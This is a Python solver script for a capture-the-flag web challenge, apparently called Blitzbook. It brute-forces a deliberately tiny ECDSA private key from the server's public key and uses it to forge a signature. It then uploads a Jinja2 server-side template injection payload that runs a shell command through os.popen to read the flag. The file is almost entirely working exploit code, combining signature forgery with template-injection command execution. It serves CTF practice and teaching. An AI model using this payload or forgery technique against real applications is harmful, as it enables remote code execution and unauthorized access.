#!/usr/bin/env python3
"""Solver for Blitzbook.

Blitzbook only hosts a page you upload if it comes with a valid ECDSA signature
over the exact HTML, verified against a fixed P-256 public key. The catch is the
key: its private scalar is tiny, so we recover it by brute force (`d * G == Q`
for small `d` -- here `d = 67`). With the private key in hand we can sign
anything, so we sign a Jinja2 SSTI payload, upload it, and fetch the one-time
rendered page to read the flag.

Usage:
    python3 solve.py                 # local instance on 127.0.0.1:22030
    python3 solve.py HOST PORT       # remote instance
"""

import re
import sys

import requests
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import ec

HOST = sys.argv[1] if len(sys.argv) >= 3 else "127.0.0.1"
PORT = int(sys.argv[2]) if len(sys.argv) >= 3 else 22030
BASE = f"http://{HOST}:{PORT}"

# render_template() runs the uploaded page as a Jinja2 template; this reads the
# flag that sits next to the app.
PAYLOAD = "{{ cycler.__init__.__globals__.os.popen('cat flag.txt').read() }}"


def recover_private_key(pub):
    """Brute-force the small private scalar behind the public key."""
    target = pub.public_numbers()
    for d in range(1, 1_000_000):
        if (
            ec.derive_private_key(d, ec.SECP256R1()).public_key().public_numbers()
            == target
        ):
            return d
    raise SystemExit("private key not small enough to brute force")


def main():
    session = requests.Session()
    pub = serialization.load_pem_public_key(
        session.get(f"{BASE}/public_key.pem").content
    )

    d = recover_private_key(pub)
    print(f"recovered private key d = {d}")
    priv = ec.derive_private_key(d, ec.SECP256R1())

    # The server normalizes CRLF to LF before verifying, so sign the LF form.
    data = PAYLOAD.encode()
    signature = priv.sign(data, ec.ECDSA(hashes.SHA256()))

    # The POST redirects to "/", which renders (and clears) the flashed link, so
    # read the link straight from that followed response.
    submitted = session.post(
        f"{BASE}/submit",
        data={"html": PAYLOAD},
        files={"signature": ("data.sig", signature)},
    )

    link = re.search(r"/hosted-pages/[0-9a-f]{32}", submitted.text)
    if not link:
        raise SystemExit("no hosted-page link returned; signature rejected?")

    page = session.get(f"{BASE}{link.group(0)}").text
    flag = re.search(r"CYBLTZ2026\{[^}]*\}", page)
    print(flag.group(0) if flag else page.strip())


if __name__ == "__main__":
    main()
